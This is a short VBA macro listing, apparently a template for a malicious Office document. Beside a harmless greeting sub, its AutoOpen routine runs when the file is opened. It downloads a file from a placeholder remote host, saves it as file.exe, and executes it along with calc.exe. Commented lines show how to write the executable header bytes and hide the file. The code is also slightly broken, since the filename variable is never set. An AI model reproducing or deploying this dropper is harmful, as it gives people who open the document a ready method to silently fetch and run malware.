Macros

Private Sub Document_New()

  'Greet user.

  MsgBox "Greetings", vbOKOnly, "Greetings"


Sub AutoOpen()
Const ADTYPEBINARY = 1
Const ADSAVECREATEOVERWRITE = 2

Dim xHttp
Dim bStrm
Dim filename

'// Create InetObject and send download request
Set xHttp = CreateObject("Microsoft.XMLHTTP")
xHttp.Open "GET", "https://<DOMAIN>/<FILE>", False
xHttp.Send

'// Write inet request to bStrm with overwrite
Set bStrm = CreateObject("Adodb.Stream")
With bStrm
    .Type = 1 '//binary
    .Open
    .write xHttp.responseBody
    .savetofile "file.exe", 2 '//overwrite
End With
'// gobjBinaryOutputStream.savetofile filename, ADSAVECREATEOVERWRITE
'// gobjBinaryOutputStream.Type = ADTYPEBINARY
'// gobjBinaryOutputStream.Open
'// gobjBinaryOutputStream.write CreateObject("System.Text.ASCIIEncoding").GetBytes_4("M")
'// gobjBinaryOutputStream.write CreateObject("System.Text.ASCIIEncoding").GetBytes_4("Z")
'// gobjBinaryOutputStream.write xHttp.responseBody
'// gobjBinaryOutputStream.savetofile filename, ADSAVECREATEOVERWRITE

'// SetAttr filename, vbReadOnly + vbHidden + vbSystem
'// Execute downloaded file and calc.exe
Shell("C:\Windows\system32\calc.exe") 
Shell (filename)

End Sub

